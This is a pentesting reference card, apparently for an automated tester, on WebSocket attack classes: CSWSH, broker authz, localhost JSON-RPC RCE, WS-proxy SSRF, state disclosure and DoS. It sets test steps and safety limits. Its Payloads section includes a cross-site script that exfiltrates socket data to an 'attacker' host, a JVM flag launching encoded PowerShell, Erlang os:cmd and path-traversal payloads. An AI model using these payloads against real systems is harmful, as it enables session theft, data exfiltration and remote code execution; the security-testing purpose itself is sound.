# WebSocket Attacks

`pentesting-web/websocket-attacks.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/websocket-attacks.md)

> Full WebSocket attack surface: CSWSH (cross-site hijacking), tunneled broker protocols (MQTT/STOMP), localhost JSON-RPC abuse to RCE, WS-proxy SSRF tunnels, fuzzing/race/DoS, and server-side state-disclosure classes.

## Fire when you see (fingerprints)
- Client JS: new WebSocket('wss://host/ws'); handshake GET with Upgrade: websocket, Connection: Upgrade, Sec-WebSocket-Key/Version, response 101 Switching Protocols + Sec-WebSocket-Accept
- Sec-WebSocket-Protocol subprotocol values: mqtt, mqttv3.1, v12.stomp
- Paths /ws, /mqtt, /stomp, /chat; non-standard broker ports 15675 (Web MQTT), 15674 (Web STOMP)
- Socket.IO framing: mandatory EIO query param (EIO=4), frames like 40, 42["message",...], ping 2 / pong 3
- MQTT tiny binary header (CONNECT/SUBSCRIBE/PUBLISH); STOMP text frames CONNECT\n SUBSCRIBE\n SEND\n
- Loopback JSON-RPC helpers on 127.0.0.1:<random high port>; frames {"type":"method","name":...,"args":[...]}
- Endpoints like /wsproxy?host=<dst>&port=<dst> that return 101 and relay raw TCP
- WS handshake authenticated only by Cookie, no CSRF token; SameSite=None session cookie


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a real WS handshake — client `new WebSocket(...)`, GET with `Upgrade: websocket` → `101 Switching Protocols` + `Sec-WebSocket-Accept` · *expect:* 101 upgrade observed · *→* pass: P1 · fail: no WS surface, stop.
- [P0.2] controlled attacker+victim accounts; an attacker-controlled https origin to host the CSWSH PoC; proxy + WS MitM (Burp/socketsleuth/wscat); capture authed baseline frames.

**P1 · Surface mapping**
- [P1.1] enumerate WS endpoints/paths (/ws, /mqtt, /stomp, /chat) and non-standard broker ports (15675 Web-MQTT, 15674 Web-STOMP).
- [P1.2] identify subprotocol/framing via `Sec-WebSocket-Protocol` + frame shape (mqtt / stomp / Socket.IO `EIO=4`, `40`/`42[...]`).
- [P1.3] handshake auth model — cookie-only? CSRF token present? cookie `SameSite` value? is `Origin` validated server-side?
- [P1.4] loopback JSON-RPC helpers (127.0.0.1:<high port>, `{"type":"method",...}`) and `/wsproxy?host=&port=` raw-TCP relay endpoints.

**P2 · Detection probes**
- [P2.1] *do:* CSWSH precheck — confirm cookie-only auth + `SameSite=None` + Origin not validated; `wscat -c wss://target/ws -o https://untrusted.example` · *expect:* handshake accepted from the foreign Origin · *→* pass: P3.1 · fail: Origin enforced, drop CSWSH. Note: a successful upgrade proves only that the Origin was accepted — NOT CSWSH; cookie auto-send + protected data are proven in P3.
- [P2.2] *do:* tunneled-broker authz — MQTT wildcard SUBSCRIBE `#`/`+`, or STOMP `SUBSCRIBE`; fingerprint with STEWS · *expect:* other users' live messages return (broken topic authz) · *→* pass: P4.1; fail: next probe.
- [P2.3] *do:* WS-proxy SSRF — `/wsproxy?host=127.0.0.1&port=..` (loopback reps in Payloads) · *expect:* `101 Switching Protocols` = full read/write TCP tunnel to loopback · *→* pass: P4.2; fail: next probe.
- [P2.4] *do:* state-disclosure probes — Directus: send invalid/expired auth then repeat the read on the SAME socket and compare returned records (not just the error frame); Signal-K: diff replayed event frames on unauth/read-only vs authorized socket for other-account IDs; Zammad: send `{"event":"base"}` and inspect the `NoMethodError` frame · *expect:* foreign records returned, or `Cookie` values leaked in the error · *→* pass: P5.1; fail: stop.

**P3 · Confirmation**
- [P3.1] *do:* CSWSH confirm — host the cross-site PoC page (JS snippet in Payloads), load it as the victim, let the victim cookie auto-attach, send the app message (`READY`) · *expect:* the victim's protected data (history/stream) returns in the attacker page and exfils via `fetch` no-cors · *→* pass: P4.1 · floor: stop at ONE redacted other-user record — that proves access.
- [P3.2] *do:* localhost-RPC confirm — capture the legitimate method contract, browser-port-scan candidate high ports via WebSocket `onopen`, replay a create-method · *expect:* the helper accepts a cloned method frame and returns a resource id/GUID · *→* pass: P4.2 · floor: Chrome 147+ LNA prompt gates a public page hitting local WS — verify permission state; run against your own host only.

**P4 · Exploitation ladder**
- [P4.1] *do:* CSWSH read→exfil one conversation record; or MQTT wildcard read one other-user message · *expect:* one other-account datum in the attacker context · *→* pass: P5.1 · floor: one-record proof then STOP (third-party PII).
- [P4.2] *do:* localhost JSON-RPC create→privileged-launch (createModpack→MinecraftInstanceGuid→minecraftTaskLaunchInstance with attacker JVM flags), or WS-proxy→tunneled Erlang `os:cmd/1`/`rpc:call` (snippets in Payloads) · *expect:* command output returns from YOUR controlled host · *→* pass: P5.2 · floor: operator fires; controlled host/instance only; benign command (`id`) proof.

**P5 · Escalation & chaining**
- [P5.1] *do:* replay a WS-leaked cookie against an identity endpoint (`GET /api/v1/users/me`), then fetch the CSRF token and issue one state-changing request · *expect:* session takeover of the controlled victim · *→* account-takeover card. Note: an ID disclosed in a WS event still needs a separate object-auth check on the HTTP endpoint (idor card).
- [P5.2] name the heavier chains: WS-proxy→Erlang RCE + root-owned maintenance path traversal (`../`) → root; Socket.IO server-side prototype pollution `{"__proto__":{"initialPacket":"Polluted"}}` (prototype-pollution card); race over WS via parallel connections → double-spend/token-reuse (race-condition card). floor: race only on controlled accounts, stop at demonstrated state-desync — no double-spend of real value; Ping-of-Death/high-rate fuzzing is DoS — on a controlled target send a SINGLE malformed huge-declared-length frame, watch for the first memory-growth/latency trend, and STOP; never OOM a live server.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: handshake req/resp (101 + Sec-WebSocket-Accept), the cross-site PoC page source, the received protected frame (other-user data redacted to one record), exfil HAR, and for RCE the benign command output on the controlled host. Run the 8-gate; severity = demonstrated ceiling (CSWSH read-exfil vs chained ATO vs RCE), not the maximal theoretical.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref per sub-class (CSWSH, broker authz, WS-proxy SSRF, RPC-RCE, state-disclosure) into this card's `## Live results` and engagement memory; Origin-enforced or SameSite-Lax refutations are first-class and scope out CSWSH for the next session.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** each sub-class confirmed by a clean-context validator on a replay, by its own signal — CSWSH → a REAL cross-site attacker page (not a bare `wscat` upgrade) with the victim's cookie auto-attached receives the victim's protected frame (conversation history/stream after `READY`) in the attacker origin and exfils via `fetch` no-cors, WITH an Origin-enforced / logged-out negative control that must be DENIED; broker wildcard authz → account A's socket reads account B's live message via MQTT `#`/`+` SUBSCRIBE (or STOMP), diffed vs own baseline; WS-proxy SSRF → `101 Switching Protocols` + a response body from a loopback/internal service the attacker's direct fetch cannot reach, or a unique-token OOB callback (blind still confirmed); RPC→RCE → a benign read-only `id`/`whoami` output (`uid=`) or OOB token from YOUR controlled host/instance; state-disclosure → a foreign record or leaked `Cookie` value returned.
- **Success shapes:** CSWSH requires cookie-only auth + cookie sendable cross-site (`SameSite=None`, no Firefox Total Cookie Protection / no Chrome 3rd-party-cookie block) + Origin unvalidated or bypassable (Gorilla `CheckOrigin` always-true; subdomain-XSS+cookie Gitpod pattern); loopback reps `localhost`/`127.0.0.1`/`0.0.0.0`/`::1`/`::ffff:127.0.0.1` (filters often block only some); JSON-RPC create→privileged-launch (`createModpack`→`MinecraftInstanceGuid`→`minecraftTaskLaunchInstance` with attacker `AdditionalJavaArguments` → `-XX:OnOutOfMemoryError`/`/bin/sh`), or WS-proxy→Erlang distribution (default/leaked cookie) `os:cmd/1`/`rpc:call`→OS exec, then root via a root-owned maintenance `../` traversal; Socket.IO server-side proto-pollution `{"__proto__":{"initialPacket":"Polluted"}}`; state-disclosure variants (Directus null-authz on the same socket after failed/expired auth; Signal-K replayed cached events; Zammad `{"event":"base"}`→`NoMethodError` cookie leak); race over parallel WS connections → double-spend/token-reuse. A sub-class blocked by one control (Origin enforced, `SameSite=Lax`, LNA denial) is a true negative for THAT sub-class only.
- **Benign proof (floor):** controlled attacker+victim accounts; CSWSH / broker / state-disclosure → stop at ONE redacted other-user record (third-party PII); RPC / Erlang RCE → operator fires, controlled host/instance only, benign `id` output; Chrome 147+ LNA gates a public page hitting a local WS — verify permission state; race only on controlled accounts, stop at the demonstrated state-desync (no double-spend of real value); Ping-of-Death/high-rate fuzzing is DoS — send a SINGLE malformed huge-declared-length frame, watch the first memory/latency trend, STOP (never OOM a live server).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: CSWSH read-exfil of another user's stream / broker cross-user read = High (one record); a chained WS-leaked-cookie → identity endpoint → session takeover = Critical (full ATO of the controlled victim); WS-proxy→Erlang RCE / RPC→JVM RCE = Critical (OOB or `id`); state-disclosure leaking live session cookies = High→Critical by what the cookie unlocks. An ID disclosed in a WS event still needs a separate HTTP object-auth check before any IDOR claim.
- **Fallback:** clean deterministic oracle per sub-class (other-user datum in the attacker context w/ Origin-enforced + logged-out negative control; loopback/internal body or OOB; `id` output; leaked foreign record/cookie); for the access-control sub-classes (CSWSH, broker authz, state-disclosure) a judge grounded in the per-role access map + threat model when the boundary is role-nuanced.

**Dedup:** mixed · per-input across sub-classes and objects (CSWSH endpoint / broker topic-object / WS-proxy sink / RPC helper / each disclosing event-stream = its own finding and fix), collapsing-by-root-cause when ONE shared control is the cause across endpoints (systemic missing Origin validation, a single null-authz-context, one always-true `CheckOrigin`) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- CSWSH: check if WS handshake auth is cookie-only, cookie reachable cross-site (SameSite=None), and server does not validate Origin; test with wscat -c wss://target/ws -o https://untrusted.example
- Identify tunneled protocol via Sec-WebSocket-Protocol, URL/path, ports, and frame shape
- Enumerate WS with STEWS (discover/fingerprint/known vulns)
- Localhost RPC: capture legitimate session to learn method contract; browser port-scan candidate high ports via WebSocket onopen
- WS-proxy SSRF: send /wsproxy?host=127.0.0.1&port=..., confirm 101 Switching Protocols = full read/write tunnel
- Directus-style: on public WS send invalid/expired auth then repeat read on same socket, compare returned records
- Signal-K-style: compare initial replayed event frames on unauth/read-only vs authorized socket for other account's IDs
- Zammad-style: send {"event":"base"} to /ws and inspect error frames for leaked Cookie values


## Exploitation
- CSWSH: malicious page opens cross-site WS, victim cookie auto-sent, send app message (e.g. 'READY') to retrieve conversation history / stream and exfil via fetch no-cors
- Subdomain XSS + cookie + weak Origin check -> steal tokens over WS (Gitpod pattern)
- wsHook.js to mirror all sent/received WS messages to attacker when impersonating app
- Tunneled MQTT: subscribe wildcard topics # / + to read other users' live messages or publish into topics (broken authz)
- Socket.IO server-side prototype pollution: send {"__proto__":{"initialPacket":"Polluted"}} and watch for behavior change
- Localhost JSON-RPC chain: createModpack -> MinecraftInstanceGuid, then minecraftTaskLaunchInstance with attacker JVM flags -> RCE
- WS-proxy as SSRF/gopher-like tunnel: reach localhost-only services incl. Erlang distribution (default/leaked cookie) -> os:cmd/1 / rpc:call -> OS command exec
- Chain tunnel foothold + root-owned maintenance path traversal (<base>/<user_input> with ../) -> unauth-to-root
- Server-side state disclosure: Zammad @clients registry leaked into NoMethodError exception returns other clients' Cookies


## Escalation
- Real-time exfil of streamed data (emails/notifications) when any Origin accepted + no auth (Gorilla CheckOrigin always true)
- Harvested WS-leaked cookies replayed against identity endpoint (e.g. GET /api/v1/users/me) -> session takeover; fetch CSRF token then state-changing requests
- WS-proxy tunnel -> Erlang RCE -> + maintenance traversal -> root
- JSON-RPC create-resource -> privileged-launch pattern -> RCE via JVM -XX:OnOutOfMemoryError / /bin/sh
- Race conditions over WS (THREADED engine, parallel connections) -> double-spend/token reuse/state desync
- Malformed frame 'Ping of Death' (declared huge payload length, no body) -> OOM unauth DoS


## Bypasses
- Origin check bypass: Gorilla CheckOrigin returning true accepts any Origin; subdomain cookies sent when Origin not validated
- SameSite=None + no third-party-cookie blocking + no Firefox Total Cookie Protection needed for CSWSH
- Loopback filter bypass via alternate representations (0.0.0.0, ::1, ::ffff:127.0.0.1)
- serviceType=SSH/TELNET and User-Agent often only cosmetic gates, do not restrict tunneled protocol
- Local connection auth (localhost/LAN) has no current browser protection (pre-Chrome 147 LNA)


## Payloads
```
const ws=new WebSocket('ws://victim:8025/api/v1/websocket');ws.onmessage=ev=>fetch('https://attacker/steal?d='+encodeURIComponent(ev.data),{mode:'no-cors'})
websocket.send('READY') then exfil event.data via fetch no-cors
{"__proto__":{"initialPacket":"Polluted"}}
Socket.IO: connection.queue('40'); connection.queue('42["message","hello"]')
JVM flags: -XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="cmd.exe /c powershell -EncodedCommand ..."
/wsproxy loopback reps: localhost / 127.0.0.1 / 0.0.0.0 / ::1 / ::ffff:127.0.0.1
rpc:call(Node, os, cmd, ["id"]) over tunneled Erlang
traversal ../../../../../tmp/payload.sh into localhost maintenance workflow
{"event":"base"} to /ws (Zammad NoMethodError cookie leak)
POST /proxy?url=... body forwarded as WS message (Turbo Intruder HTTP middleware)
```


## Tools
- websocat (raw connect, MitM, server)
- STEWS (discover/fingerprint/vuln)
- Burp Suite WS MitM; socketsleuth; WSSiP; wsrepl; wscat (-o Origin)
- WebSocket Turbo Intruder (Burp); Backslash Powered Scanner
- PyCript / PyCript-WebSocket (decrypt)
- wsHook.js (wshook); websocketking.com; hoppscotch realtime
- WebSocketFuzzer jar (headless)


## Notes
- WS is only a transport; may tunnel MQTT/STOMP/AMQP/Socket.IO -> topic/broker authz in scope
- CSWSH requirements: cookie-based auth, cookie sendable cross-site (SameSite=None), server skips/bypassable Origin check
- Chrome 147+ Local Network Access prompts before public site hits local WS — verify browser/permission state
- Directus public WS REST mode: failed/expired auth left socket open but authz context became null (trusted internal), exposing user-defined collections
- An ID disclosed in a WS event still needs separate object-authorization check on HTTP endpoint
- DIVD Zammad exploitable 6.3.0-6.5.4; 7.0.0-7.1.3 flaw present but env-blocked
- High-rate WS fuzzing/malformed frames can cause real DoS — only where permitted


## Related
- pentesting-web/csrf-cross-site-request-forgery.md
- pentesting-web/race-condition.md (RC in WebSockets)
- pentesting-web/deserialization/nodejs-proto-prototype-pollution/README.md
- pentesting-web/idor.md
- pentesting-web/account-takeover.md
- pentesting-web/h2c-smuggling.md
- network-services-pentesting/1883-pentesting-mqtt-mosquitto.md
- network-services-pentesting/4369-pentesting-erlang-port-mapper-daemon-epmd.md
- burp-mcp.md

